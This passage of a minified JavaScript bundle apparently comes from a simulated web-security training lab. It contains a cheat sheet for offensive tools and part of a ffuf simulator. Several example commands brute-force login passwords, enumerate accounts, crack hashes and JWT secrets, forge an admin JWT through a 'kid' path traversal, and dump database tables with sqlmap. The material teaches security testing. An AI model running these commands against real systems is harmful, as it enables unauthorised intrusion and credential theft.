import{a as zn,b as Xn,c as or,d as rr,e as ir,f as Jn,g as Vn,h as ar,i as lr}from"/tracks/web/assets/chunk.6HY67UKO.8388f4.js";import{a as Cs}from"/tracks/web/assets/chunk.USOLLUJM.8388f4.js";import{a as mr,w as gr}from"/tracks/web/assets/chunk.XEFGDBC7.8388f4.js";import{B as fr,L as hr,c as cr,i as ur,s as bs,v as dr,w as Qn,y as pr}from"/tracks/web/assets/chunk.OBXBRTVT.8388f4.js";import{A as bn,B as ps,C as ns,D as Vs,E as Qt,F as yn,a as He,b as Bo,c as mt,d as Ot,e as Go,f as zo,g as xe,h as tt,i as Pe,j as Ie,k as It,l as Oe,m as Ve,n as Dt,o as Js,p as Ye,q as Pt,r as Ct,s as wn,t as lt,u as ws,v as Et,w as Os,x as _n,y as ut,z as at}from"/tracks/web/assets/chunk.CTCRZ5ZW.8388f4.js";import{a as Bn,c as Gn}from"/tracks/web/assets/chunk.WKMYJOW3.8388f4.js";import{ca as Ko,i as Xo,j as Jo,k as Vo,ka as Zo,la as Wn,ma as vn,r as Sn,ra as Yo,t as Qo,ta as er,ua as tr}from"/tracks/web/assets/chunk.AQ4BNSIR.8388f4.js";import"/tracks/web/assets/chunk.OQAUHIZ6.8388f4.js";import{a as gn,i as Uo,k as qo}from"/tracks/web/assets/chunk.X3KUEOKG.8388f4.js";import{b as $n,d as Mo,e as Ho,h as Do,l as Fo,m as _o,r as Wo}from"/tracks/web/assets/chunk.OOGVO5TU.8388f4.js";import{g as sr,i as nr}from"/tracks/web/assets/chunk.NORI4RCO.8388f4.js";import"/tracks/web/assets/chunk.2JV67JG2.8388f4.js";import"/tracks/web/assets/chunk.3TMFWQ5F.8388f4.js";import"/tracks/web/assets/chunk.E4KXU7GI.8388f4.js";import"/tracks/web/assets/chunk.NDFTNJCE.8388f4.js";import{a as Ht}from"/tracks/web/assets/chunk.MHEEIWTI.8388f4.js";import{b as hn,c as Ls,g as Ns,i as Po,s as mn}from"/tracks/web/assets/chunk.OKOOTUUU.8388f4.js";import{e as $t,i as Bt,l as Io,s as ss,t as Vt,w as gs,x as $s}from"/tracks/web/assets/chunk.DEO3UGIF.8388f4.js";import"/tracks/web/assets/chunk.VPMWCP4U.8388f4.js";import"/tracks/web/assets/chunk.NAXZIGHO.8388f4.js";import"/tracks/web/assets/chunk.RBQ4OPNS.8388f4.js";import{c as fn}from"/tracks/web/assets/chunk.V53WNFA3.8388f4.js";import{b as Ze}from"/tracks/web/assets/chunk.K36XF645.8388f4.js";import{c as ht,m as ye}from"/tracks/web/assets/chunk.3CPWNDZ4.8388f4.js";import"/tracks/web/assets/chunk.TRQ67A2D.8388f4.js";import{j as jo}from"/tracks/web/assets/chunk.TJW6447U.8388f4.js";import{J as Oo,M as Co,b as Lo,c as ze,d as Nt,e as it,f as pn,g as No,m as Fn}from"/tracks/web/assets/chunk.5SVKUBAK.8388f4.js";import"/tracks/web/assets/chunk.JYSITELL.8388f4.js";var _i=String.raw`
#Network
ffuf|try many words in one place of a request|ffuf -w list[:KEYWORD] -u address [option]...|-w FILE~the word list. Several lists: -w a.txt:USER -w b.txt:PASS;-u URL~the address. FUZZ is replaced with every word. FUZZ may stand anywhere: path, host name, header, cookie, data;-H "Name: value"~add a header;-b "n=v"~cookies;-X METHOD~method;-d DATA~send data with POST;-r~follow redirects;-mc LIST~show these status codes, or all;-ms -mw -ml -mr -mt~show answers with this size, number of words, number of lines, text (regular expression) or time (>500);-fc -fs -fw -fl -fr -ft~the same, but hide them;-ac~work out by itself what an answer for "not there" looks like, and hide it;-e .php,.bak~try every word with these endings too;-recursion~go on inside every folder that is found;-recursion-depth N~but only N levels deep;-mode MODE~several lists: clusterbomb (all combinations), pitchfork (line by line), sniper (one list, places marked with §);-request FILE~take the request from a file, as saved by a proxy;-request-proto http~the protocol for that file;-t N~threads, 40 unless you say otherwise;-rate N~at most N requests per second;-p 0.1~wait between requests;-x URL~use a proxy;-replay-proxy URL~send only the hits through this proxy;-ic~skip lines of the list that begin with #;-enc FUZZ:b64encode~encode the words;-o FILE -of csv~save the results: json, csv, md, html;-c~colours;-v~full addresses;-s~only the words that matched|ffuf -w /usr/share/wordlists/common.txt -u https://shop.example/FUZZ~Folders and files;ffuf -w /usr/share/wordlists/subdomains.txt -u https://shop.example/ -H "Host: FUZZ.shop.example" -ac~Virtual hosts;ffuf -w names.txt -u https://shop.example/login -d "user=FUZZ&pass=x" -H "Content-Type: application/x-www-form-urlencoded" -fr "Unknown user"~Which accounts exist
gobuster|find folders, virtual hosts and subdomains. Modes: dir, vhost, dns, fuzz|gobuster MODE [option]...|dir -u URL -w LIST~folders and files;-x php,bak~dir: also with these endings;-s 200,301 -b ''~dir: show only these status codes. -b must be empty then;-b 403,404~dir: hide these status codes;--exclude-length N~hide answers of this size, for sites that say 200 to everything;-e~dir: print full addresses;-f~dir: a slash behind every word;-r~follow redirects;vhost -u URL -w LIST --append-domain~virtual hosts: the word goes into the Host header;--domain NAME~vhost: the domain, when URL is an address with numbers. dns: the domain to search (also --do);dns --domain NAME -w LIST~names in the DNS;-c~cookies. In dns: show CNAME records;fuzz -u URL -w LIST~the word replaces FUZZ;-H "Name: value"~add a header;-U NAME -P PASS~Basic sign-in;-t N~threads, 10 unless you say otherwise;-d 100ms~wait between requests;-k~accept bad certificates;--proxy URL~use a proxy;-o FILE~save the results;-q~no headings|gobuster dir -u https://shop.example -w /usr/share/wordlists/common.txt -x php,txt~Folders and files;gobuster vhost -u http://192.0.2.10 --domain shop.example --append-domain -w /usr/share/wordlists/subdomains.txt~Virtual hosts;gobuster dns --domain shop.example -w /usr/share/wordlists/subdomains.txt~Names in the DNS
feroxbuster|find folders and files, and go on inside every folder|feroxbuster -u address -w list [option]...|-x php,bak~also try these endings;-d N~how deep to go, 4 unless you say otherwise;-n~do not go into folders;-C 404,403~hide status codes;-S -W -N -X~hide by size, words, lines, regular expression;-s 200,301~show only these status codes;-H "Name: value"~add a header;-b "n=v"~cookies;-r~follow redirects;-k~accept bad certificates;-t N~threads;--rate-limit N~requests per second;--dont-extract-links~do not follow links in the pages;-D~do not hide pages that look like "not found";-p URL~use a proxy;-q --silent~less output;-o FILE~save the results|feroxbuster -u https://shop.example -w /usr/share/wordlists/small.txt -k -C 404~A first look
whatweb|name the software behind a site|whatweb [option]... address...|-v~a long report: what was found, how, and the headers;-a 3~ask more questions when something was recognised;-H "Name: value"~add a header;-U TEXT~another User-Agent;-c "n=v"~cookies;-u NAME:PASS~Basic sign-in;--follow-redirect=never~stay at the first answer;--proxy HOST:PORT~use a proxy;-i FILE~addresses from a file;-g TEXT~search for a text;--no-errors~no error messages;--color=never~no colours;--log-brief=FILE~save one line for each address. Also --log-verbose and --log-json|whatweb https://shop.example~One line about the site;whatweb -v https://shop.example~How it knows that;whatweb --no-errors 10.20.4.0/24~A whole network
wafw00f|is there a web application firewall in front of a site|wafw00f [option]... address...|-a~name every firewall that fits, not only the first;-r~do not follow redirects;-t NAME~test for one product;-l~list the products it knows;-p URL~use a proxy;-o FILE~save the result: csv, json or txt;-T N~seconds to wait|wafw00f https://shop.example~Sends one normal request and some that look like attacks, and compares the answers
nikto|search a web server for common mistakes and forgotten files|nikto -h address [option]...|-h URL~the site;-p PORT~the port;-ssl~use https;-id NAME:PASS~Basic sign-in;-Add-header "Name: value"~add a header;-Tuning 23~only these kinds of test: 1 interesting files, 2 misconfiguration, 3 information, b software. x turns the choice round;-useproxy URL~use a proxy;-maxtime 60s~stop after this time;-Pause N~seconds between two tests;-Display 1234~show more: redirects, cookies, answers with 200, sign-in pages;-o FILE~save the report. The ending decides: txt, csv, json, htm|nikto -h https://shop.example~Noisy: hundreds of requests, all with the word Nikto in the log;nikto -h https://shop.example -o report.csv~Keep the result
httpx|ask many hosts which ones have a web server, and what it says|httpx -u address, or a list from a pipe|-l FILE~hosts from a file;-sc~status code;-title~title of the page;-server~name of the server;-td~technology;-cl -ct~length and type of the answer;-location~where a redirect goes;-ip~address;-rt~time;-fr~follow redirects;-p 80,443,8080~try these ports;-path /admin~ask for this path;-mc 200,301 -fc 404~show or hide status codes;-ms -mr -fs -fe~show or hide by text or regular expression;-er RE~print what fits;-H "Name: value"~add a header;-http-proxy URL~use a proxy;-json~one JSON object per line;-silent~only the results;-o FILE~save|subfinder -d shop.example -silent > hosts.txt~First the names;httpx -l hosts.txt -sc -title -td~Then the web servers
subfinder|find subdomains in sources that others have collected|subfinder -d domain [option]...|-d NAME~the domain;-dL FILE~several domains;-s crtsh,dnsdumpster~only these sources;-es NAME~not this source;-ls~list the sources;-nW~only names that are in the DNS today;-oI~with -nW: also the address;-oJ -cs~JSON with all sources;-silent~only the names;-v~show the source of every name;-o FILE~save|subfinder -d shop.example~Passive: nothing is sent to the target
hydra|guess names and passwords of a sign-in page|hydra [option]... host service [module option]|-l NAME~one name;-L FILE~names from a list;-p PASS~one password;-P FILE~passwords from a list;-C FILE~pairs, name:password;-e nsr~also try no password (n), the name itself (s) and the name backwards (r);-x MIN:MAX:CHARSET~build passwords, for example 4:4:1 for four digits;-u~first all names with one password, then the next password;-f~stop at the first hit;-t N~attempts at the same time, 16 unless you say otherwise;-W N~seconds between two attempts;-c N~one attempt every N seconds;-s PORT~another port;-S~use TLS;-V~show every attempt;-o FILE~save what was found;-U~explain the module, with the service as the only word|hydra -l mary -P /usr/share/wordlists/Passwords/top-100.txt shop.example https-get /private~Basic sign-in;hydra -L names.txt -P top.txt shop.example https-post-form "/login:user=^USER^&pass=^PASS^:F=Wrong password"~A form. The text after F= stands on the page when it did not work;hydra -L names.txt -p Winter2026 -u shop.example https-post-form "/login:user=^USER^&pass=^PASS^:S=302"~S= is the sign of success
hashcat|find the text behind a hash|hashcat -m MODE -a ATTACK hash-or-file [list or mask]...|-m N~the kind of hash: 0 MD5, 100 SHA-1, 1400 SHA-256, 3200 bcrypt, 16500 JWT, 1600 htpasswd (apr1), 10 and 20 MD5 with salt;-a 0~try the words of a list;-a 1~two lists, joined together;-a 3~a mask: ?l small letter, ?u big letter, ?d digit, ?s sign, ?a all;-a 6 -a 7~a list and a mask behind or in front;-r FILE~change every word with these rules;-i~a mask that grows;-1 ?l?d~an own set of characters, used as ?1;--show~what was found before;--left~what is still open;--username~the lines begin with a name and a colon;--identify~which kind of hash is this;-o FILE~save;--potfile-disable~do not remember results;--stdout~only print the words|hashcat -m 0 hashes.txt /usr/share/wordlists/passwords.txt~Words from a list;hashcat -m 0 hashes.txt /usr/share/wordlists/passwords.txt -r /usr/share/hashcat/rules/common.rule~With changes, such as Summer2026!;hashcat -m 16500 token.txt /usr/share/wordlists/Passwords/jwt-secrets.txt~The key of a signed token;hashcat -m 0 hash.txt -a 3 ?u?l?l?d~A mask
john|find the text behind a hash|john [option]... file|--wordlist=FILE~try the words of FILE;--rules~also try changed words, like Harbour1;--format=NAME~the kind of hash: raw-md5, raw-sha1, raw-sha256, bcrypt, HMAC-SHA256 for tokens;--show~passwords found so far;--mask=?u?l?l?d~build words from a mask;--stdout~only print the words;--list=formats~the kinds it knows|john --format=raw-md5 --wordlist=/usr/share/wordlists/passwords.txt hashes.txt~Try every word;john --show --format=raw-md5 hashes.txt~What was found
jwt_tool|read, change, sign and test JSON Web Tokens|jwt_tool TOKEN [option]...|TOKEN~alone: show what is inside;-C -d LIST~try the words of a list as the key;-C -p TEXT~is this the key?;-I -pc NAME -pv VALUE~set a claim in the payload. For the header: -hc and -hv;-T~change values in a menu;-S hs256 -p KEY~sign again with this key. Also rs256, es256, ps256 with -pr FILE;-X a~four tokens with alg none;-X n~the same token without a signature;-X b~signed with an empty key;-X k -pk FILE~key confusion: the public key becomes the key of HS256;-X i~put an own public key into the header (jwk);-X s -ju URL~an own set of keys at this address (jku);-V -pk FILE~check the signature with a public key. -jw FILE for a JWKS;-t URL -rh "Authorization: Bearer TOKEN"~send every new token to this address;-t URL -rc "name=TOKEN"~the same with a cookie;-cv TEXT~this text is on the page when the token was accepted;-M pb~a list of all usual tests, sent one after the other;-np~without the proxy of the settings;-b~print only the tokens|jwt_tool eyJhbGciOi...~What is in the token;jwt_tool TOKEN -C -d /usr/share/wordlists/Passwords/jwt-secrets.txt~A weak key;jwt_tool TOKEN -I -hc kid -hv "../../dev/null" -pc role -pv admin -S hs256 -p ""~The key comes from an empty file;jwt_tool -t https://api.shop.example/me -rh "Authorization: Bearer TOKEN" -M pb~Test a service. The settings and your own keys are in ~/.jwt_tool
sqlmap|find SQL injection and show what it gives away|sqlmap -u address [option]...|-u URL~the address with its parameters, in quotes;-r FILE~take the request from a file, as saved by a proxy;--data=TEXT~data of a POST request, also JSON;--cookie=TEXT -H TEXT -A TEXT~cookies, a header, the User-Agent;-p NAME~test only this parameter. A star (*) in the request marks any other place;--batch~never ask, always take the usual answer;--level=1..5~more places and more variants: cookies from 2, User-Agent and Referer from 3;--risk=1..3~also tests that can change data, such as OR from 3;--technique=BEUST~only these: boolean, error, union, stacked, time;--dbms=NAME~do not guess the database;-b --current-user --current-db --is-dba~facts about the database;--dbs~names of the databases;--tables -D DB~tables;--columns -D DB -T TABLE~columns;--dump -D DB -T TABLE -C a,b~the content. Take as little as possible: --start 1 --stop 3;--count~number of rows;--search -C pass~where is a column with this name?;--sql-query=SQL~your own question;--file-read=FILE~a file of the database server;--tamper=space2comment~change the payload to get past a filter. --list-tampers shows all;--string=TEXT --not-string=TEXT~a text that stands only on the right (or wrong) page;--forms --crawl=N~find the places by itself;--csrf-token=NAME~a hidden token that must be fetched every time;--second-url=URL~the result is on another page;--proxy=URL~use a proxy;--flush-session~forget what was found before;-v 3~show every payload|sqlmap -u "https://shop.example/item?id=1" --batch~Is there a hole?;sqlmap -u "https://shop.example/item?id=1" --batch --tables -D public~What is in the database;sqlmap -r request.txt -p id --batch --dump -T users --stop 2~Two rows are enough as proof. Results: ~/.local/share/sqlmap/output
http|a friendly client for the web and for APIs (HTTPie)|http [METHOD] address [item]...|name=value~a field. The data are sent as JSON, or as a form with -f;name:=5~a field with a JSON value: number, true, list;name==value~a parameter in the address;Name:value~a header;name@file~upload a file, with -f;-f~send a form;-v~show the request too;-h~only the headers of the answer;-b~only the body;-p HhBb~choose what to show: request (big letters) and answer (small letters);-F~follow redirects;-a NAME:PASS~sign in with Basic;-A bearer -a TOKEN~sign in with a token;--session=NAME~remember cookies and sign-in until the next command;--offline~only show what would be sent;--verify=no~accept bad certificates;--proxy=http:http://127.0.0.1:8118~use a proxy;--check-status~an exit code for errors;-o FILE~save|http https://api.shop.example/items~Colours, and JSON in order;http POST https://api.shop.example/login name=mary pass=x~Send JSON;http --session=mary https://shop.example/account~Go on with the cookies of mary
https|the same as http, but the address begins with https://|https [METHOD] address [item]...||https shop.example/items~Short for http https://shop.example/items
wfuzz|try many words in one place of a request|wfuzz [option]... address|-w FILE~a word list for FUZZ. The second one is for FUZ2Z;-z range,1-50~numbers. Also list,a-b-c and file,FILE,md5;-m zip~several lists: line by line. Otherwise all combinations;--hc 404~hide this status code. Also --hl lines, --hw words, --hh characters;--sc 200~show only this status code. Also --sl, --sw, --sh;--hs TEXT --ss TEXT~hide or show by text;-d DATA~send data with POST;-H "Name: value"~add a header;-b "n=v"~cookies;-X METHOD~method;-t N~connections, 10 unless you say otherwise;-L~follow redirects;-p 127.0.0.1:8118:HTTP~use a proxy;-c~colours;-f FILE,csv~save|wfuzz -c -w /usr/share/wordlists/common.txt --hc 404 https://shop.example/FUZZ~Folders and files;wfuzz -z range,1-60 --hh 0 https://shop.example/invoice?id=FUZZ~Numbers
nuclei|look for known mistakes with templates in YAML|nuclei -u address [option]...|-u URL~the address. Several: -u a -u b, or a list with -l FILE;-t PATH~use this template or folder. Otherwise all of ~/nuclei-templates;-tags a,b~only templates with one of these tags. -etags leaves out;-id NAME~only this template. * is allowed;-s high,critical~only these severities;-tl~list the templates;-validate~check your own template for mistakes;-H "Name: value"~add a header;-V name=value~a variable for the template;-dreq -dresp~show requests or answers. -debug shows both;-rl N~at most N requests per second;-p http://127.0.0.1:8118~use a proxy;-jsonl~one JSON object per finding;-o FILE~save;-silent~only findings|nuclei -u https://shop.example~All templates;nuclei -u https://shop.example -t my.yaml -dresp~Try your own template and look at the answers;nuclei -t my.yaml -validate~Is the template correct?
testssl|check the TLS settings of a server|testssl.sh [option]... host[:port]|-p~only the protocol versions;-s~only the kinds of ciphers;-S~only the certificate;-h~only the headers of the answer;-U~only what is known about weaknesses that can be seen from outside;--quiet~without heading;--color 0~no colours;--jsonfile FILE~save as JSON. Also --csvfile and --logfile|testssl.sh shop.example~Everything;testssl.sh -p -S shop.example:8443~Versions and certificate on another port
testssl.sh|the same as testssl|testssl.sh [option]... host[:port]||testssl.sh shop.example~Check the TLS settings
qpscan|read a site that runs Quillpress|qpscan --url address [option]...|-e u~names of users. u1-20 for more numbers;-e ap~plugins. With --plugins-detection aggressive also those that no page mentions;-e at,cb,dbe~themes, copies of the settings file, exports of the database;-U NAME -P FILE~try passwords for this user. -U also takes a list or a file;--password-attack xmlrpc~use xmlrpc.php instead of the login page;--stealthy~only look at the first page;--cookie-string "n=v"~cookies;--disable-tls-checks~accept bad certificates;--proxy http://127.0.0.1:8118~use a proxy;-o FILE~save|qpscan --url https://blog.example -e ap,u~Plugins and users;qpscan --url https://blog.example -U mary -P /usr/share/wordlists/passwords.txt~Try passwords
arjun|find parameters that no page mentions|arjun -u address [option]...|-m GET~how to send: GET, POST or JSON;-w FILE~another list of names;-c N~names per request, 250 unless you say otherwise;--include "a=1&b=2"~send this every time;--headers "Name: value"~add headers. \\n between two;-d SECONDS~wait between requests;-t N~connections;--stable~one request at a time;-oJ FILE -oT FILE~save as JSON or text;-q~print nothing|arjun -u https://shop.example/search~Names in the address;arjun -u https://shop.example/api/user -m JSON~Names in a JSON body
gf|search with a named pattern|gf [option] name [file]|-list~the names that there are;-dump~show the grep command instead of running it;-save NAME FLAGS PATTERN~make your own. It goes to ~/.gf/NAME.json|cat urls.txt | gf redirect~Addresses with a parameter that may lead to other sites;gf -save tokens -oE 'tok_[a-z0-9]+'~A new pattern
waybackurls|addresses of a domain that a web archive remembers|waybackurls [option] domain...|-dates~when each address was saved;-no-subs~without subdomains|waybackurls shop.example | sort -u > old.txt~Old addresses. The site itself is not asked
gau|addresses of a domain from several archives|gau [option]... domain...|--subs~with subdomains;--blacklist png,css~leave out these endings;--mc 200~only this status. --fc leaves out;--mt text/html~only this type. --ft leaves out;--from 202401 --to 202412~only this time;--fp~the same page with other values only once;--json~as JSON;--o FILE~save|gau --subs --blacklist png,css shop.example~Without pictures and style sheets
semgrep|search code by its meaning, not by its letters|semgrep [scan] --config rules.yaml [path]...|--config FILE~a file or folder with rules in YAML. Some are in /usr/share/semgrep-rules;-e PATTERN -l LANG~one pattern without a file. $X stands for anything, ... for any number of things;--severity ERROR~only rules with this severity;--include "*.py" --exclude tests~which files;--json -o FILE~save as JSON;--autofix~change the files as the key fix says. With --dryrun only show it;--validate~check the rules;--error~an exit code when something was found;--no-git-ignore~also files that Git ignores;-q~only the findings|semgrep --config /usr/share/semgrep-rules .~All rules on this folder;semgrep -l python -e 'eval($X)' app.py~One pattern;semgrep --validate --config my.yaml~Is my rule correct?
trufflehog|find keys and passwords in files and in the history of Git|trufflehog git file:///path [option]...|git file:///PATH~every commit of a repository on this computer;filesystem PATH~files and folders;--json~one JSON object per finding;--since-commit ID~only newer commits;--branch NAME~only this branch;-x FILE~leave out paths, one regular expression per line;--include-detectors=AWS,JWT~only these kinds;--config FILE~your own kinds, in YAML;--fail~exit code 183 when something was found|trufflehog git file:///home/learner/shop~Also what was deleted long ago;trufflehog filesystem . --json~Files only
git-dumper|get the repository of a site that shows its folder .git|git-dumper [option]... address folder|-j N~requests at the same time;-H NAME=VALUE~add a header;-b NAME~try this branch too;-u TEXT~user agent;--proxy 127.0.0.1:8118~use a proxy|git-dumper https://shop.example/.git shop~Then: cd shop, git log
sourcemapper|write the source files that a source map contains|sourcemapper -output folder -url address|-url URL~the source map. A file works too;-jsurl URL~a script. The address of the map is taken from its last line;-output DIR~where to write;-header "Name: value"~add a header;-insecure~accept bad certificates;-proxy URL~use a proxy|sourcemapper -output src -jsurl https://shop.example/static/app.js~From script to source
jwt_tool.py|the same as jwt_tool|jwt_tool.py token [option]...||jwt_tool.py $TOKEN~Show what is in a token
`;var Wi={H:"many",X:"str",b:"many",d:"str",data:"str","data-ascii":"str","data-binary":"str",http2:"bool","ignore-body":"bool",r:"bool",raw:"bool",recursion:"bool","recursion-depth":"int","recursion-strategy":"str","replay-proxy":"str",sni:"str",timeout:"int",u:"str",x:"str",k:"bool",compressed:"bool",i:"bool",cookie:"many",V:"bool",ac:"bool",acc:"many",ach:"bool",ack:"str",acs:"many",c:"bool",json:"bool",maxtime:"int","maxtime-job":"int",noninteractive:"bool",p:"str",rate:"int",s:"bool",sa:"bool",se:"bool",sf:"bool",t:"int",v:"bool",h:"bool",help:"bool",mc:"str",ml:"str",mmode:"str",mr:"str",ms:"str",mt:"str",mw:"str",fc:"str",fl:"str",fmode:"str",fr:"str",fs:"str",ft:"str",fw:"str",D:"bool",e:"str",enc:"many",ic:"bool",mode:"str",request:"str","request-proto":"str",w:"many",o:"str",od:"str",of:"str",or:"bool","debug-log":"str","audit-log":"str"},Bi={cc:"str",ck:"str",config:"str",search:"str",scraperfile:"str",scrapers:"str","input-cmd":"str","input-num":"str","input-shell":"str",preflight:"str",postflight:"str"},Kn=`Fuzz Faster U Fool - 2.1.0-dev

HTTP OPTIONS:
  -H                  Header "Name: Value", separated by colon. Can be given more than once
  -X                  HTTP method to use
  -b                  Cookie data "NAME1=VALUE1; NAME2=VALUE2"
  -d                  POST data
  -http2              Use HTTP2 protocol (default: false)
  -ignore-body        Do not fetch the response content (default: false)
  -r                  Follow redirects (default: false)
  -raw                Do not encode URI (default: false)
  -recursion          Scan recursively. Only the FUZZ keyword works, and the URL (-u) has to end in it (default: false)
  -recursion-depth    Maximum recursion depth (default: 0)
  -recursion-strategy "default" follows redirects to a folder, "greedy" goes into every match (default: default)
  -replay-proxy       Send matched requests again through this proxy
  -sni                Target TLS SNI, does not support the FUZZ keyword
  -timeout            HTTP request timeout in seconds (default: 10)
  -u                  Target URL
  -x                  Proxy URL. For example: http://127.0.0.1:8118

GENERAL OPTIONS:
  -V                  Show version information (default: false)
  -ac                 Automatically calibrate filtering options (default: false)
  -acc                Custom auto-calibration string. Can be used multiple times. Implies -ac
  -ach                Per host autocalibration (default: false)
  -ack                Autocalibration keyword (default: FUZZ)
  -acs                Auto-calibration strategy: basic, advanced. Implies -ac
  -c                  Colorize output (default: false)
  -json               JSON output, one record per line (default: false)
  -maxtime            Maximum running time in seconds for the entire process (default: 0)
  -maxtime-job        Maximum running time in seconds per job (default: 0)
  -noninteractive     Disable the interactive console (default: false)
  -p                  Seconds of delay between requests, or a range. For example "0.1" or "0.1-2.0"
  -rate               Rate of requests per second (default: 0)
  -s                  Print only the results (silent mode) (default: false)
  -sa                 Stop on all error cases. Implies -sf and -se (default: false)
  -se                 Stop on spurious errors (default: false)
  -sf                 Stop when > 95% of responses return 403 Forbidden (default: false)
  -t                  Number of concurrent threads (default: 40)
  -v                  Verbose output: full URL and redirect location with the results (default: false)

MATCHER OPTIONS:
  -mc                 Match HTTP status codes, or "all" for everything (default: 200-299,301,302,307,401,403,405,500)
  -ml                 Match amount of lines in response
  -mmode              Matcher set operator. Either of: and, or (default: or)
  -mr                 Match regexp
  -ms                 Match HTTP response size
  -mt                 Match milliseconds to the first response byte, greater or less than. EG: >100 or <100
  -mw                 Match amount of words in response

FILTER OPTIONS:
  -fc                 Filter HTTP status codes from response. Comma separated list of codes and ranges
  -fl                 Filter by amount of lines in response. Comma separated list of line counts and ranges
  -fmode              Filter set operator. Either of: and, or (default: or)
  -fr                 Filter regexp
  -fs                 Filter HTTP response size. Comma separated list of sizes and ranges
  -ft                 Filter by milliseconds to the first response byte, greater or less than. EG: >100 or <100
  -fw                 Filter by amount of words in response. Comma separated list of word counts and ranges

INPUT OPTIONS:
  -D                  DirSearch wordlist compatibility mode: %EXT% in the list becomes the extensions of -e (default: false)
  -e                  Comma separated list of extensions. Extends FUZZ keyword
  -enc                Encoders for keywords, eg. 'FUZZ:urlencode b64encode'
  -ic                 Ignore wordlist comments (default: false)
  -mode               Multi-wordlist operation mode. Available modes: clusterbomb, pitchfork, sniper (default: clusterbomb)
  -request            File containing the raw http request
  -request-proto      Protocol to use along with raw request (default: https)
  -w                  Wordlist file path and (optional) keyword separated by colon. eg. '/path/to/wordlist:KEYWORD'

OUTPUT OPTIONS:
  -o                  Write output to file
  -od                 Directory path to store matched results to
  -of                 Output file format: json, ejson, html, md, csv, ecsv (or 'all') (default: json)
  -or                 Don't create the output file if we don't have results (default: false)

EXAMPLE USAGE:
  Find files and folders. Leave out answers of 42 bytes. Colored, verbose output.
    ffuf -w /usr/share/wordlists/common.txt -u https://site.example/FUZZ -mc all -fs 42 -c -v

  Find virtual hosts through the Host header.
    ffuf -w /usr/share/wordlists/subdomains.txt -u https://site.example/ -H "Host: FUZZ.site.example" -ac

  Send JSON. Match all answers that do not contain the word "error".
    ffuf -w entries.txt -u https://site.example/api -X POST -H "Content-Type: application/json" \\
      -d '{"name": "FUZZ"}' -mc all -fr "error"

  Not simulated in this lab: -cc -ck -config -input-cmd -scrapers -search -preflight -postflight

`,Gi="200-299,301,302,307,401,403,405,500",$r={status:"Response status",size:"Response size",word:"Response words",line:"Response lines",regexp:"Regexp",time:"Response time"},Zn={status:["Status","fc","mc"],size:["Size","fs","ms"],word:["Word","fw","mw"],line:["Line","fl","ml"],regexp:["Regexp","fr","mr"],time:["Time","ft","mt"]};function wr(e,t){let s=u=>({error:`${Zn[e][0]} filter or matcher (-${Zn[e][1]} / -${Zn[e][2]}): invalid value${e==="status"?"":":"} ${u}`});if(e==="regexp"){let u=/FUZZ|[A-Z]{3,}/.test(t);return at(t,"")?{kind:e,v:t,test:i=>{let h=t;if(u)for(let[p,S]of Object.entries(i.input))h=h.split(p).join(S.replace(/[.*+?^${}()|[\]\\]/g,"\\$&"));let q=at(h,"");return!!q&&q.test(i.head+i.text)}}:s(t)}if(e==="time"){let u=/^([<>])(\d+)$/.exec(t);return u?{kind:e,v:t,test:i=>u[1]===">"?i.ms>+u[2]:i.ms<+u[2]}:s(t)}if(e==="status"&&t==="all")return{kind:e,v:t,test:()=>!0};let n=[];for(let u of t.split(",")){let i=/^(\d+)(?:-(\d+))?$/.exec(u.trim());if(!i||i[2]&&+i[2]<=+i[1])return s(u);n.push([+i[1],+(i[2]??i[1])])}let o={status:"status",size:"size",word:"words",line:"lines"}[e];return{kind:e,v:t,test:u=>n.some(([i,h])=>u[o]>=i&&u[o]<=h)}}var br={urlencode:Dt,urlencodeall:e=>[...ze(e)].map(t=>"%"+t.charCodeAt(0).toString(16).padStart(2,"0")).join(""),b64encode:e=>it(ze(e)),hexencode:e=>[...ze(e)].map(t=>t.charCodeAt(0).toString(16).padStart(2,"0")).join(""),upper:e=>e.toUpperCase(),lower:e=>e.toLowerCase(),md5:e=>mt(e),htmlescape:e=>e.replace(/[&<>"']/g,t=>`&#${t.charCodeAt(0)};`)};async function yr(e){let t=e.args.map(k=>k.replace(/^--?/,"").split("=")[0]).find((k,ee)=>/^-/.test(e.args[ee])&&Bi[k]),s;try{s=Ct(e.args,Wi,{usage:Kn})}catch(k){throw t&&k instanceof ye?new ye(`Encountered error(s): 1 errors occured.
	* -${t} is not simulated here`,1):k}let n=s.o,o=[];if(n.h||n.help)return e.out(Kn),0;if(n.V)return e.out(`ffuf version: 2.1.0-dev
`),0;let u={method:n.X??"GET",url:n.u??"",headers:[],data:n.d??n.data??n["data-ascii"]??n["data-binary"]??""},i=n.mode??"clusterbomb";!n.u&&!n.request&&o.push("-u flag or -request flag is required"),["clusterbomb","pitchfork","sniper"].includes(i)||o.push(`Input mode (-mode) ${i} not recognized`);let h=[];if(n.request){let k=xe(e,n.request);if(k===null)o.push(`could not open request file: open ${n.request}: ${tt(e,n.request)}`);else{let ee=ps(k);if(!ee)o.push("malformed request supplied");else{u.method=n.X??ee.method;let ie=/^https?:\/\//i.test(ee.target);n.u||(u.url=ie?ee.target:`${n["request-proto"]??"https"}://${ee.host??""}${ee.target}`);for(let[he,de]of ee.headers)/^(content-length|accept-encoding)$/i.test(he)||u.headers.push([he,de]);u.data||(u.data=ee.body)}}}for(let k of n.H??[]){let ee=k.indexOf(":");if(ee<1){o.push('Header defined by -H needs to have a value. ":" should be used as a separator');continue}let ie=k.slice(0,ee).trim(),he=k.slice(ee+1).trim();u.headers=u.headers.filter(([de])=>de.toLowerCase()!==ie.toLowerCase()),u.headers.push([/[A-Z]{4}/.test(ie)?ie:ie.replace(/(^|-)([a-z])/g,(de,Ue,Ee)=>Ue+Ee.toUpperCase()),he])}let q=[...n.b??[],...n.cookie??[]].join("; ");q&&u.headers.push(["Cookie",q]);let p=n.e?n.e.split(",").map(k=>k.trim()).filter(Boolean):[];for(let k of(n.w??[]).flatMap(ee=>ee.split(","))){let ee=/^(.*):([^:/\\]+)$/.exec(k),ie=ee?ee[1]:k,he=ee?ee[2]:"FUZZ";if(i==="sniper"&&ee){o.push("sniper mode does not support wordlist keywords");continue}let de=ie==="-"?"-":e.abs(ie),Ue=ie==="-"?null:tt(e,ie);if(Ue){o.push(Ue==="no such file or directory"?`stat ${de}: ${Ue}`:Ue==="is a directory"?`read ${de}: ${Ue}`:`open ${de}: ${Ue}`);continue}let 